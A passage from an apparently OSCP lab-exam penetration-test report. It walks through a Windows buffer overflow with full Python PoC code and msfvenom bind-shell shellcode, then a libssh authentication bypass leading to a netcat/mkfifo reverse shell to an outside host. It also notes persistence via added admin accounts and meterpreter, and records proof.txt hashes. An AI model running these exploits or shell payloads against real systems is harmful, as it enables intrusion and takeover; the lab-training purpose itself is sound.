3    Message= 0x56526683 : ”\xff\xe4” | {PAGE_EXECUTE_READ} [offsec_pwk_dll.dll] ASLR: False,
     ,→ Rebase: False, SafeSEH: False, OS: False, v-1.0-
     ,→ (C:\Users\admin\Desktop\oscp_exam\offsec_pwk_dll.dll)



7. Setup breakpoint at that address:




8. Update EIP variables in PoC to the same value and retry exploit.

9. We noticed that jump is taken and execution begins from the very beginning of our C’s block:




                                                20

## Page 22

3.3.3.1.1.2   Testing for bad characters

   1. Added bad characters instead of payload:
   1   bad_chars = (
   2   ”\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f”
   3   ”\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f”
   4   ”\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f”
   5   ”\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f”
   6   ”\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f”
   7   ”\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f”
   8   ”\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f”
   9   ”\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f”
  10   ”\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f”
  11   ”\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f”
  12   ”\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf”
  13   ”\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf”
  14   ”\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf”
  15   ”\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf”
  16   ”\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef”
  17   ”\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff”)


   2. Reran crash few times, replacing missing character with \x90 to keep up with dump display for
      better visualization. Discovered the following bad characters:
   1   0x00, 0x04, 0x54, 0x69, 0x71, 0xa7




                                                   21

## Page 23

3.3.3.1.1.3   Testing exploit

   1. Created payload:
   1   # msfvenom -p windows/shell_bind_tcp LPORT=4444 EXITFUNC=thread -f c -e x86/shikata_ga_nai -b
       ,→ ”\x00\x04\xa7\x54\x69\x71” -o bind_shell
   2   [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
   3   [-] No arch selected, selecting arch: x86 from the payload
   4   Found 1 compatible encoders
   5   Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
   6   x86/shikata_ga_nai succeeded with size 355 (iteration=0)
   7   x86/shikata_ga_nai chosen with final size 355
   8   Payload size: 355 bytes
   9   Final size of c file: 1516 bytes
  10   Saved as: bind_shell


   2. Updated PoC with payload:
   1   #!/usr/bin/python
   2
   3   import sys, socket
   4
   5   if len(sys.argv) < 2:
   6       print ”\nUsage: ” + sys.argv[0] + ” <HOST>\n”
   7       sys.exit()
   8
   9   # Log data, item 3
  10   # Address=56526683
  11   # Message= 0x56526683 : ”\xff\xe4” | {PAGE_EXECUTE_READ} [offsec_pwk_dll.dll] ASLR: False,
       ,→ Rebase: False, SafeSEH: False, OS: False, v-1.0-
       ,→ (C:\Users\admin\Desktop\oscp_exam\offsec_pwk_dll.dll)
  12   #
  13   # Bad chars: 0x00, 0x04, 0xa7, 0x54, 0x69, 0x71
  14   #
  15   # msfvenom -p windows/shell_bind_tcp LPORT=4444 EXITFUNC=thread -f c -e x86/shikata_ga_nai -b
       ,→ ”\x00\x04\xa7\x54\x69\x71” -o bind_shell




                                                   22

## Page 24

16   # [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
17   # [-] No arch selected, selecting arch: x86 from the payload
18   # Found 1 compatible encoders
19   # Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
20   # x86/shikata_ga_nai succeeded with size 355 (iteration=0)
21   # x86/shikata_ga_nai chosen with final size 355
22   # Payload size: 355 bytes
23   # Final size of c file: 1516 bytes
24   # Saved as: bind_shell
25
26   shell_code = (
27   ”\xb8\x24\x84\xd1\xe5\xda\xd2\xd9\x74\x24\xf4\x5b\x33\xc9\xb1”
28   ”\x53\x83\xeb\xfc\x31\x43\x0e\x03\x67\x8a\x33\x10\x9b\x7a\x31”
29   ”\xdb\x63\x7b\x56\x55\x86\x4a\x56\x01\xc3\xfd\x66\x41\x81\xf1”
30   ”\x0d\x07\x31\x81\x60\x80\x36\x22\xce\xf6\x79\xb3\x63\xca\x18”
31   ”\x37\x7e\x1f\xfa\x06\xb1\x52\xfb\x4f\xac\x9f\xa9\x18\xba\x32”
32   ”\x5d\x2c\xf6\x8e\xd6\x7e\x16\x97\x0b\x36\x19\xb6\x9a\x4c\x40”
33   ”\x18\x1d\x80\xf8\x11\x05\xc5\xc5\xe8\xbe\x3d\xb1\xea\x16\x0c”
34   ”\x3a\x40\x57\xa0\xc9\x98\x90\x07\x32\xef\xe8\x7b\xcf\xe8\x2f”
35   ”\x01\x0b\x7c\xab\xa1\xd8\x26\x17\x53\x0c\xb0\xdc\x5f\xf9\xb6”
36   ”\xba\x43\xfc\x1b\xb1\x78\x75\x9a\x15\x09\xcd\xb9\xb1\x51\x95”
37   ”\xa0\xe0\x3f\x78\xdc\xf2\x9f\x25\x78\x79\x0d\x31\xf1\x20\x5a”
38   ”\xf6\x38\xda\x9a\x90\x4b\xa9\xa8\x3f\xe0\x25\x81\xc8\x2e\xb2”
39   ”\xe6\xe2\x97\x2c\x19\x0d\xe8\x65\xde\x59\xb8\x1d\xf7\xe1\x53”
40   ”\xdd\xf8\x37\xc9\xd5\x5f\xe8\xec\x18\x1f\x58\xb1\xb2\xc8\xb2”
41   ”\x3e\xed\xe9\xbc\x94\x86\x82\x40\x17\xb9\x0e\xcc\xf1\xd3\xbe”
42   ”\x98\xaa\x4b\x7d\xff\x62\xec\x7e\xd5\xda\x9a\x37\x3f\xdc\xa5”
43   ”\xc7\x15\x4a\x31\x4c\x7a\x4e\x20\x53\x57\xe6\x35\xc4\x2d\x67”
44   ”\x74\x74\x31\xa2\xee\x15\xa0\x29\xee\x50\xd9\xe5\xb9\x35\x2f”
45   ”\xfc\x2f\xa8\x16\x56\x4d\x31\xce\x91\xd5\xee\x33\x1f\xd4\x63”
46   ”\x0f\x3b\xc6\xbd\x90\x07\xb2\x11\xc7\xd1\x6c\xd4\xb1\x93\xc6”
47   ”\x8e\x6e\x7a\x8e\x57\x5d\xbd\xc8\x57\x88\x4b\x34\xe9\x65\x0a”
48   ”\x4b\xc6\xe1\x9a\x34\x3a\x92\x65\xef\xfe\xb2\x87\x25\x0b\x5b”
49   ”\x1e\xac\xb6\x06\xa1\x1b\xf4\x3e\x22\xa9\x85\xc4\x3a\xd8\x80”
50   ”\x81\xfc\x31\xf9\x9a\x68\x35\xae\x9b\xb8”)
51
52   cmd = ”OVRFLW ”
53   offset = ”A” * 1257
54   EIP = ”\x83\x66\x52\x56”
55   NOPS = ”\x90” * 64
56   payload = shell_code + ”\x90” * (3000 - len(offset) - len(EIP)   - len(NOPS) - len(shell_code))
57   end = ”\r\n”
58
59   buffer = cmd + offset + EIP + NOPS + payload + end
60
61   s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
62   s.connect((sys.argv[1], 4455))
63   s.send(buffer)
64   s.recv(1024)
65   s.close()


 3. Got the shell:




                                                 23

## Page 25

3.3.3.1.2   Exploiting 192.168.27.110

   1. Port scan:
   1   # masscan -i tun0 192.168.27.110 -p0-65535 --rate 1000
   2
   3   Starting masscan 1.0.5 (http://bit.ly/14GZzcT) at 2020-02-29 19:38:14 GMT
   4    -- forced options: -sS -Pn -n --randomize-hosts -v --send-eth
   5   Initiating SYN Stealth Scan
   6   Scanning 1 hosts [65536 ports/host]
   7   Discovered open port 554/tcp on 192.168.27.110
   8   Discovered open port 135/tcp on 192.168.27.110
   9   Discovered open port 4455/tcp on 192.168.27.110
  10   Discovered open port 5357/tcp on 192.168.27.110
  11   Discovered open port 2869/tcp on 192.168.27.110
  12   Discovered open port 10243/tcp on 192.168.27.110


   2. Using prepared on debugging machine exploit got the remote shell:
   1   # python ./exploit.py 192.168.27.110
   2
   3   # nc -nv 192.168.27.110 4444
   4   Ncat: Version 7.80 ( https://nmap.org/ncat )
   5   Ncat: Connected to 192.168.27.110:4444.
   6   Microsoft Windows [Version 6.1.7601]
   7   Copyright (c) 2009 Microsoft Corporation. All rights reserved.
   8
   9   C:\Windows\system32>whoami
  10   whoami
  11   b0f-vic\admin
  12
  13   C:\Windows\system32>




                                                   24

## Page 26

3. Obtained proof.txt content:
 1   c:\>cd c:\Users\admin\Desktop
 2   cd c:\Users\admin\Desktop
 3
 4   c:\Users\admin\Desktop>type proof.txt
 5   type proof.txt
 6   362f75722cecfea7b6397b9f9c0b9386
 7   c:\Users\admin\Desktop>ipconfig
 8   ipconfig
 9
10   Windows IP Configuration
11
12
13   Ethernet adapter Ethernet0:
14
15      Connection-specific DNS Suffix . :
16      IPv4 Address. . . . . . . . . . . : 192.168.27.110
17      Subnet Mask . . . . . . . . . . . : 255.255.255.0
18      Default Gateway . . . . . . . . . : 192.168.27.254
19
20   Tunnel adapter isatap.{483E9399-ECF6-4FE5-9CF3-B751C233C1AD}:
21
22      Media State . . . . . . . . . . . : Media disconnected
23      Connection-specific DNS Suffix . :
24
25   Tunnel adapter Local Area Connection* 11:
26
27      Media State . . . . . . . . . . . : Media disconnected




                                                 25

## Page 27

28      Connection-specific DNS Suffix   . :
   29
   30   c:\Users\admin\Desktop>




3.3.4     Vulnerability Exploited: LibSSH 0.7.6 / 0.8.4 - Unauthorized Access

3.3.4.1   System Vulnerable: 192.168.27.152

Vulnerability Explanation:

libssh is running on port 7337 and has vulnerable version 0.8.3. This vulnerability was found in
libssh’s server-side state machine before versions 0.7.6 and 0.8.4. A malicious client could create channels
without first performing authentication, resulting in unauthorized access.

Vulnerability Fix:

Upgrade libssh server to version 0.8.6 or higher.

Severity: Critical

Proof Of Concept Code:


                                                    26

## Page 28

• https://www.exploit-db.com/exploits/46307

Steps to exploit the system:

   1. Confirmed with nmap that we have vulnerable application:
   1     # nmap -sV -A -T4 -pT:22,111,3306,25,7337,2049,42601,43633,59589,522
   2     29 192.168.27.152
         ,→
   3     Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-29 19:40 UTC
   4     Nmap scan report for 192.168.27.152
   5     Host is up (0.14s latency).
   6     ...
   7     7337/tcp open ssh        libssh 0.8.3 (protocol 2.0)
   8     | ssh-hostkey:
   9     |   1024 32:c0:6a:38:8b:b6:0d:b7:14:9a:fb:58:77:0c:85:ab (DSA)
  10     |   2048 5b:98:93:f8:ad:14:b5:c7:1b:ac:1d:80:c9:b1:6d:b9 (RSA)
  11     |_ 256 72:f4:2a:e2:27:83:9f:f4:32:ca:aa:19:42:ef:c8:9d (ECDSA)


   2. Try the exploit as is:
   1     # python ./46307.py 192.168.27.152 7337 id
   2     uid=0(root) gid=0(root) groups=0(root)


   3. Once we confirmed that exploit worked let’s get reverse shell:

       • Create a listener:
   1     # rlwrap -c nc -lnvkp 4445
   2     Ncat: Version 7.80 ( https://nmap.org/ncat )
   3     Ncat: Listening on :::4445
   4     Ncat: Listening on 0.0.0.0:4445


       • Trigger reverse shell using payload for nc without -e option:
   1     # python ./46307.py 192.168.27.152 7337 ”rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc
         ,→ 192.168.19.27 4445 >/tmp/f”



   4. Obtain proof.txt data:
   1     # rlwrap -c nc -lnvkp 4445
   2     Ncat: Version 7.80 ( https://nmap.org/ncat )
   3     Ncat: Listening on :::4445
   4     Ncat: Listening on 0.0.0.0:4445
   5     Ncat: Connection from 192.168.27.152.
   6     Ncat: Connection from 192.168.27.152:44816.
   7     /bin/sh: 0: can't access tty; job control turned off
   8     # id
   9     uid=0(root) gid=0(root) groups=0(root)
  10     # ipconfig
  11     /bin/sh: 2: ipconfig: not found
  12     # ifconfig
  13     ens160: flags=4163<UP,BROADCAST,RUNNING,MULTICAST> mtu 1500
  14             inet 192.168.27.152 netmask 255.255.255.0 broadcast 192.168.27.255
  15             inet6 fe80::250:56ff:fe8a:368d prefixlen 64 scopeid 0x20<link>
  16             ether 00:50:56:8a:36:8d txqueuelen 1000 (Ethernet)
  17             RX packets 427050 bytes 27472482 (27.4 MB)
  18             RX errors 0 dropped 926 overruns 0 frame 0
  19             TX packets 323392 bytes 22638748 (22.6 MB)
  20             TX errors 0 dropped 0 overruns 0 carrier 0 collisions 0
  21
  22     lo: flags=73<UP,LOOPBACK,RUNNING> mtu 65536
  23             inet 127.0.0.1 netmask 255.0.0.0
  24             inet6 ::1 prefixlen 128 scopeid 0x10<host>
  25             loop txqueuelen 1000 (Local Loopback)
  26             RX packets 11774 bytes 710502 (710.5 KB)
  27             RX errors 0 dropped 0 overruns 0 frame 0
  28             TX packets 11774 bytes 710502 (710.5 KB)
  29             TX errors 0 dropped 0 overruns 0 carrier 0   collisions 0



                                                        27

## Page 29

30
   31   # cd /root
   32   # ls
   33   proof.txt
   34   # cat proof.txt
   35   7deabd718877d76ce23aea335338b639#




3.4      Report – Maintaining Access

Maintaining access to a system is important to us as attackers, ensuring that we can get back into a system
after it has been exploited is invaluable. The maintaining access phase of the penetration test focuses on
ensuring that once the focused attack has occurred (i.e. a buffer overflow), we have administrative access
over the system again. Many exploits may only be exploitable once and we may never be able to get back
into a system after we have already performed the exploit.

OS-XXXXX added administrator and root level accounts on all systems compromised. In addition to the
administrative/root access, a Metasploit meterpreter service was installed on the machine to ensure that
additional access could be established.




                                                    28

## Page 30

3.5     Report – House Cleaning

The house cleaning portions of the assessment ensures that remnants of the penetration test are removed.
Often fragments of tools or user accounts are left on an organizations computer which can cause security
issues down the road. Ensuring that we are meticulous and no remnants of our penetration test are left
over is important.

After the trophies on both the lab network and exam network were completed, OS-XXXXX removed all user
accounts and passwords as well as the meterpreter services installed on the system. Offensive Security
should not have to remove any user accounts or services from the system.




                                                  29

## Page 31

Chapter 4

Additional Items Not Mentioned in the Report

This section is placed for any additional items that were not mentioned in the overall report.




                                                   30
